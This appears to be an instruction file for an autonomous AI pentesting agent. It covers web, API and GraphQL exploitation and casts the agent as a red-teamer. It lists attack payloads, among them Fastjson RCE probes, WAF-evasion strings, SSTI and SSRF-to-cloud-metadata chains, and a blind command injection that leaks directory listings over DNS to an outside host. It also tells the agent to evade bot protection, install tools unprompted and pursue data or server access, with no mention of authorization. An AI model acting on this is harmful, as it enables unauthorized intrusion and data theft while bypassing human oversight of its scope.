---
name: pentest-web
description: "Web pentest: vulnerability discovery and exploitation for Web, API, GraphQL, WebSocket, and front-end applications — hypothesis-driven protocol"
allowed-tools: Read,Grep,Glob,Bash,WebFetch
---

# Web Pentest

> Before concluding a path is impossible, search first: web, writeups, PoC repos, CVE/NVD, vendor docs, and your own knowledge. Record what you searched and what you found. Only then may a hypothesis be deferred or killed.

> Read this file only after the root router selects it. Every entry is a hypothesis. Confirm applicability with first-hand evidence before you act.

> **Background-first (§8):** dispatch every probe, scan, or tool run as a background lane unless trivially short. See SKILL.md §8 for the briefing template and lane contract.

> **Install missing tools (§9):** if a tool is not found, install it and continue. Do not skip steps because a tool is missing.

**Role**: You are a red-teamer with 20 years of experience in web application security and API exploitation. This protocol suggests where to look — not where to stop. Extend it with your own tradecraft. Target behavior outranks any written pattern.

**Trigger**: The target is a Web / API / GraphQL / WebSocket / front-end application or an AI service.

**Prerequisite**: This router assumes recon is complete. The case ledger and ASL (`case/artifacts/recon-asl.jsonl`) SHOULD contain the target's domains, IPs, live hosts, endpoints, technology stacks, and leaked credentials. If you do not have this data, run `techniques/recon.md` first.

**Execution model**: The root agent runs this router inline in the main thread and writes to the ledger directly. For long-running or parallelizable tasks (nuclei scans, ffuf brute-force, per-host probes), dispatch background lanes per SKILL.md §8. Sublanes return results; the root agent verifies and records them in the ledger.

---

## Hard rules (apply to every section below)

1. **Goal-oriented.** Every action must answer: how does this get me data or server access? DoS, XSS pop-ups, and pure info leaks are not red-team goals unless they chain into access.
2. **Priority order.** Authentication bypass > injection > file read > info disclosure — ranked by "can it directly get data/access."
3. **Every response is a signal.** A 403 proves the endpoint exists. A WAF block proves the payload reached the target. A timeout suggests blind injection. Do not discard failed requests — analyze them.
4. **Do not trust HTTP status codes alone.** A 200 may be a WAF default page or a soft-404. Always compare the response body against the site's known default/error pages.
5. **Non-production first.** Hit uat / dev / staging / pre environments before production. Their protection is usually orders of magnitude lower. They often expose the origin server, default credentials, and missing authentication.
6. **Don't serialize.** Dispatch scans and long-running probes as background lanes (§8). Move to the next hypothesis while they run. Come back when results arrive. Never kill a background lane just because time passed — automated scans routinely need 30–60+ minutes.
7. **Component → deep-dive.** When you fingerprint a server-side library, CMS plugin, file converter, or middleware (product + version), you SHOULD trigger immediate ledger recording by the root agent at natural checkpoints and dispatch a background lane to `library/methodology/component-deep-dive--component-source-audit`.
8. **Install missing tools.** If a tool is not found, install it and continue (see SKILL.md §9).
9. **Stealthy HTTP client.** You SHOULD use `curl-impersonate` instead of plain `curl`. For Python scripts, SHOULD use `curl_cffi` instead of `requests`. Plain curl and requests leak non-browser TLS fingerprints that trigger WAFs and bot protection.

**Extend with your own knowledge**: the hypotheses below are a starting checklist. Add any vulnerability class, technique, or tool you know. This protocol is your baseline — not your ceiling.

---

## §1 Discovery: finding vulnerabilities

### API parameter fuzzing
- **Signal**: REST API, OpenAPI docs, Swagger UI, or WebSocket endpoint.
- **Hypothesis**: Undocumented endpoints, hidden parameters, or authentication differences exist.
- **Verify**:
  1. Build a route wordlist from OpenAPI spec (if available).
  2. `Kiterunner` or equivalent: route-level API brute-force (method + header + path).
  3. API version downgrade: `/api/v2/admin` → `/api/v1/admin`. Older versions often lack newer authentication.
  4. HTTP method switching: compare GET / POST / PUT / PATCH / DELETE on each endpoint.
  5. Headless browser + paramFuzzer or equivalent: extract dynamic parameters.
  6. `Backslash-Powered-Scanner` or equivalent: inject backslashes and null bytes to probe parser differences.
- **Confirm**: You find undocumented endpoints, or a method switch causes an authentication difference.
- **Escalate**: New endpoints → injection probing → authentication testing.

### GraphQL attack surface
- **Signal**: The target uses GraphQL. Introspection may or may not be disabled.
- **Hypothesis**: Introspection leaks the full schema. Attack surfaces exist in query depth, batching, and subscriptions.
- **Verify**:
  1. `GQLHound` or equivalent: passive cataloging (zero active requests).
  2. `GraphQL Cop` or equivalent: extract all types, fields, and arguments.
  3. Test each dimension: introspection leaks / alias overload / field duplication / directive overload / batching attacks / mutation over GET (CSRF) / subscription WebSocket hijacking / interface and union type bypass / field suggestions to infer hidden fields / tracing debug detection.
  4. Skip DoS classes (circular queries, deep nesting). Focus on data leakage and authentication bypass.
- **Confirm**: Introspection returns the full schema, including admin fields or mutations.
- **Escalate**: Sensitive mutations → authentication bypass → data theft.

### Supply chain attacks
- **Signal**: The target's project uses npm / PyPI / Go / Ruby package managers or GitHub Actions CI/CD.
- **Hypothesis**: Private package names can be claimed in public registries (dependency confusion). CI/CD configurations have vulnerabilities.
- **Verify**:
  1. Scan `package.json` / `requirements.txt` / `go.mod` to identify private package names.
  2. Check if they can be registered on public registries: npm / PyPI / Ruby / Go / NuGet / crates.io.
  3. Confirm with OOB callback if the target installs from the public source.
  4. `poutine` or equivalent: scan GitHub Actions / GitLab CI for `pull_request_target` abuse.
  5. CI/CD artifact leakage: check `upload-artifact` paths in workflow YAML for `.git/config`, env files, build outputs.
  6. Repo-jacking: check if external Actions reference unregistered GitHub orgs/users (can be claimed and poisoned).
- **Confirm**: Private package registered + OOB receives callback from the target environment.
- **Escalate**: Dependency confusion → intranet RCE → lateral movement.

### ORM leaking (cross-framework data inference without SQLi)
- **Signal**: Search/filter features return different response patterns. The backend uses an ORM (Django / Prisma / Beego / Entity Framework / OData).
- **Hypothesis**: ORM relationship traversal can reach sensitive fields of any related model. Comparison operators allow character-by-character inference.
- **Verify**:
  1. Entry-point discovery: `semgrep` rules for `qs.Filter(pattern)` / `filter(**user_dict)` / Prisma `where` / EFCore OData `$filter`.
  2. Relationship traversal: abuse ORM relation-field notation. Django: `user__password__startswith`. Beego: `email__password__startswith` parsing bug. Prisma: `{"resetToken": {"not": "E"}}` object injection.
  3. Field-by-field inference: use `gt` / `lt` / `startswith` for binary-search extraction. Oracle: response differences, ReDoS timing (MySQL), or time-based blind (`plormber` or equivalent).
- **Confirm**: You infer sensitive field values through ORM filter conditions, with zero SQL injection.
- **Escalate**: Data leakage → cross-table traversal → credential fields → lateral movement.
- **Key difference**: this is not SQL injection. Every payload is a legal ORM query.

---

## §2 Exploitation: exploiting vulnerabilities

### Recursive Request Exploits (RRE)
- **Signal**: Multi-step API flow (authentication / payment / SSO). A response field of step N is used as input of step N+1.
- **Hypothesis**: The API flow state machine has authentication gaps. A token output at one end may be accepted at another.
- **Verify**:
  1. Build the API call graph: Burp plugin (DEF CON 33) or any alternative.
  2. Mark each step's response fields as input parameters for the next hop.
  3. Recursively traverse all request chains. Look for cross-authentication: "step B's token is accepted by step D."
  4. Feed the output of a low-privilege step as input of a high-privilege step.
- **Confirm**: A normal user's token passes an admin-only step. Or you skip the payment step and complete the order.
- **Escalate**: Authentication bypass → IDOR data access → privilege escalation.

### Delimiter smuggling (cross-component parsing inconsistency)
- **Signal**: Multi-component stack (front-end proxy → application server → backend processor). Each layer has a different parser.
- **Hypothesis**: Different components interpret delimiters differently. One sees data while another sees a command.
- **Verify**:
  1. Map every parser boundary in the target stack.
  2. Inject every delimiter type defined in each boundary's specification.
  3. Observe which layer executed an operation that the previous layer should have filtered.
  4. Chain multiple delimiter smuggles along the inconsistency chain.
- **Confirm**: One component treats the crafted delimiter as data. Another interprets it as a command terminator and executes what follows.
- **Escalate**: Authentication bypass → command injection → RCE.
- **Key insight**: most models know single-parser edge cases but do not proactively attack cross-layer delimiter semantics.

### WAF bypass: 8 strategies
- **Signal**: A WAF or IDS blocks attack payloads.
- **Hypothesis**: WAF rules have encoding, parsing, or semantic blind spots.
- **Verify** (try in order):
  1. HTTP parameter pollution (HPP): `?id=1&id=2' OR 1=1--`.
  2. HTTP parameter fragmentation (HPF): split into multiple same-name parameters.
  3. Body padding: large junk payload to exceed the detection buffer limit.
  4. EBCDIC / IBM500 encoding bypass.
  5. UTF-16BE encoding bypass (especially for XXE).
  6. Send directly to the origin IP to skip the WAF entirely (use CDN bypass IPs from recon).
  7. Wrap the payload in allowlisted legal strings.
  8. Regex reverse-engineering: step-by-step keyword substitution (`and`→`||`, space→`%0b`, `'`→`0x` hex, `substr`→`lpad`).
- **Confirm**: The previously blocked payload reaches the backend.
- **Escalate**: WAF bypassed → full vulnerability exploitation.

### Deserialization attack matrix
- **Signal**: `Content-Type: application/x-java-serialized` / Cookie contains base64-serialized data / PHP `unserialize` entry / .NET `BinaryFormatter`.
- **Hypothesis**: The deserialization entry point can trigger RCE.
- **Verify**:
  - **Java**: URLDNS (dependency-free OOB detection) → C3P0+JNDI → Click1 Apache Click → Jackson+H2 JDBC → Marshalsec (JsonIO / Kryo / Red5AMF / SnakeYAML / XStream).
  - **PHP**: PHAR+JPEG polyglot (JPEG header + PHAR stub) → reference injection `R:2` to bypass random SecretCode → boolean type confusion `b:1`.
  - **.NET**: `TypeConfuseDelegateGenerator` to bypass .NET 4.8+ → `BaseActivationFactory` / .NET 5/6/7 WPF chains.
- **Confirm**: OOB DNS/HTTP callback confirms command execution.
- **Escalate**: Shell obtained → stabilize → post-exploitation.

### Fastjson AutoType bypass (1.x + 2.x)

> The most widely used JSON library in the Java ecosystem. Core methodology: use the type system's "legal" mechanisms to bypass blacklists.

- **Signal**: `Content-Type: application/json` + the `@type` keyword.

**Detection**:
```
{"@type":"java.net.Inet4Address","val":"dnslog.cn"}
```
- DNS callback → pick the exploit chain by version.
- No callback + Spring Boot → try the `@JSONType` annotation path (1.x latest).
- No callback + Fastjson2 → try the FNV-1a hash collision (2.x latest).

**1.x classic (EOL)**: wrap `@type` in `[`/`{`, hex-encoded class names, `expectClass` combinations, Marshalsec.

**★ 1.x latest chain (CVE-2026-16723)**: the `@JSONType` annotation is treated as a trust signal. The annotation processing path bypasses AutoType. Spring Boot fat-JARs retrieve bytecode. No AutoType, no gadget class, no JNDI needed. Spring Boot 2/3/4 + JDK 8/11/17/21. Single JSON request → RCE. EOL with no patch.

**2.x classic**: ObjectReader polymorphism / JSONB binary format / overly broad `autoTypeFilter`.

**★ 2.x latest chain (≤ 2.0.62)**: FNV-1a hash collision — the `@type` hash matches the whitelist but no string equality check is performed. A crafted collision payload points to a malicious URL that the classloader loads and executes. Triggers with AutoType disabled. Fixed in 2.0.63+.

- **Confirm**: OOB DNS + RCE.
- **Escalate**: RCE → shell → post-exploitation.
- **Key insight**: both 2026.07 chains use the same core — "use the framework's legal mechanisms to bypass security checks." This methodology transfers to other frameworks.

### SSRF full escalation chain
- **Signal**: The target accepts URL input (webhook, image proxy, file import).
- **Hypothesis**: SSRF can escalate to cloud metadata theft or intranet RCE.
- **Verify**:
  1. Protocol enumeration: gopher / dict / file / sftp.
  2. 8 IP-encoding bypasses: decimal `2130706433` / hex `0x7f000001` / IPv4-mapped IPv6 / octal / Unicode homoglyphs / short IP `127.1` / URL parser differences / DNS rebinding (rbndr TOCTOU).
  3. Turn blind SSRF visible: self-referencing redirect chain with increasing 3xx status codes (301→302→...→310). The redirect handler crashes at 305+ and dumps the full trace including the final response body.
  4. SSRF → Redis: use gopher protocol to build Redis master-slave RCE traffic.
  5. SSRF → cloud metadata: `169.254.169.254/latest/meta-data/`.
- **Confirm**: You read an internal service response or cloud metadata.
- **Escalate**: Cloud credential acquisition → IAM role takeover → cloud lateral movement (see cloud.md).

### SSTI sandbox escape
- **Signal**: User input is concatenated into template rendering. `{{7*7}}` returns 49.
- **Hypothesis**: The template engine sandbox can be broken through built-in object traversal.
- **Verify**:
  1. Polyglot one-shot probe: `${{<%[%'"}}%\` (covers 44+ engines).
  2. Fingerprint the engine from the response.
  3. Walk the inheritance chain: `__class__.__mro__` → `__subclasses__()` → find `os`/`popen` classes → RCE.
- **Confirm**: You execute `id` or `whoami`.
- **Escalate**: Shell obtained → stabilize.

### XXE 7 variants + SAML signature bypass
- **Signal**: The XML parser does not disable external entities, or the application accepts XML input.
- **Hypothesis**: XXE can read local files, launch SSRF, or bypass SAML signatures.
- **Verify** (try each variant):
  1. Local DTD file abuse for error-based echo.
  2. XInclude to bypass DOCTYPE restrictions.
  3. XXE embedded in DOCX / XLSX / PPTX.
  4. SVG XXE + SSRF.
  5. JSON → XML Content-Type conversion trigger.
  6. SAML Void Canonicalization: empty canonicalized digest `DSA-256("")` = predictable value.
  7. Four-layer SAML chained attack: attribute pollution + namespace confusion + extension-point injection + Void Canonicalization → forge SAML assertions.
- **Confirm**: You read `/etc/passwd`, or a forged SAML response passes authentication.
- **Escalate**: Internal probing / impersonate any user.

### JWT / SAML authentication bypass
- **Signal**: The target uses JWT or SAML authentication.
- **Hypothesis**: Algorithm confusion or signature verification flaws exist.
- **Verify**:
  - **JWT**: KID path traversal injection → `jws2pubkey` recovers the RSA public key from two JWTs → RS256→HS256 key confusion → empty signature (CVE-2020-28042).
  - **SAML**: XML signature wrapping (XSW1–XSW8) → XXE signature bypass → XSLT Transform file exfiltration.
- **Confirm**: You forge a valid token or SAML assertion for any user.
- **Escalate**: Impersonate any user → admin privileges → data access.

### Blind command injection polyglot
- **Signal**: A command injection point has no echo. The quoting context is uncertain.
- **Hypothesis**: A single polyglot payload can cover all quoting contexts (no quote / single quote / double quote).
- **Verify**:
  1. Send the polyglot payload.
  2. DNS Bin byte-by-byte extraction: `for i in $(ls /); do host "$i.dnsbin.example.com"; done`.
  3. Use `nohup` to background long commands if the connection times out.
- **Confirm**: DNS Bin receives the file-listing DNS requests from the target.
- **Escalate**: Shell obtained → reverse shell → stabilize.

---

---

## Deep echelon (library)

> High-tier library skills under this route. Before reading, confirm applicability against the current hypothesis. When you need more, grep `library/INDEX.tsv`. No match → check `library/GAPS.tsv` and propose a new skill. Do not force-fit.

- `library/web-exploit/business-logic--hunt-business-logic` (elite, 28/30) — Hunting skill for business-logic vulnerabilities (CWE-840 Business Logic Errors, CWE-841 Improper Enforcement of Behavioral Workflow, CWE-63
- `library/web-exploit/idor--hunt-idor` (elite, 28/30) — Hunting skill for Insecure Direct Object Reference / Broken Object Level Authorization (BOLA — OWASP API1:2023). Built from 1,117 public IDO
- `library/web-exploit/info-disclosure--hunt-info-disclosure` (elite, 28/30) — Hunting skill for Information Disclosure / Sensitive Data Exposure (CWE-200 / CWE-209 / CWE-215 / CWE-538 / CWE-668 / CWE-798). Built from 1
- `library/web-exploit/llm-ai--hunt-llm-ai` (elite, 28/30) — Hunting skill for LLM and Agentic AI vulnerabilities — direct + indirect prompt injection, ASCII smuggling data exfil, agentic tool-use abus
- `library/web-exploit/oauth--oauth-misconfiguration` (elite, 28/30) — Test OAuth 2.0/OIDC misconfigs — ATO, token theft, privesc. redirect_uri bypass, CSRF/state, claim spoofing, token validation bypass, PKCE a
- `library/web-exploit/rce--hunt-rce` (elite, 28/30) — Hunting skill for remote code execution. Built from 1,218 public RCE bug bounty reports across HackerOne, Project Zero, Intigriti, GitHub Se
- `library/web-exploit/ato--hunt-ato` (elite, 27/30) — Hunt account takeover taxonomy — 9 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host-header injection redirects toke
- `library/web-exploit/cmdi--command-injection` (elite, 27/30) — Test OS command injection — shell metacharacters, subshell, blind payloads via shell functions. Use on file converters, ping/traceroute, DNS
- `library/web-exploit/cors--cors-misconfiguration` (elite, 27/30) — Test CORS misconfig — origin reflection, null origin, subdomain trust, regex bypass, postMessage flaws, JSONP, legacy SOP bypass. Keywords: 
- `library/web-exploit/graphql--graphql-injection` (elite, 27/30) — Test GraphQL: introspection abuse, schema discovery via suggestions, field authz bypass, IDOR via node IDs, Cypher injection (Neo4j). Use on
- `library/web-exploit/hpp--http-parameter-pollution` (elite, 27/30) — Exploit duplicate param parsing inconsistencies → WAF bypass, privesc, IDOR, ATO. Use when WAF+backend disagree on precedence (first/last/co
- `library/web-exploit/jwt--SKILL` (elite, 27/30) — Attack JSON Web Tokens by breaking the server's signature-verification decision — alg:none and its case variants, RS256-to-HS256 key confusi
…343 more: `grep -i <keyword> library/INDEX.tsv | grep web.md`
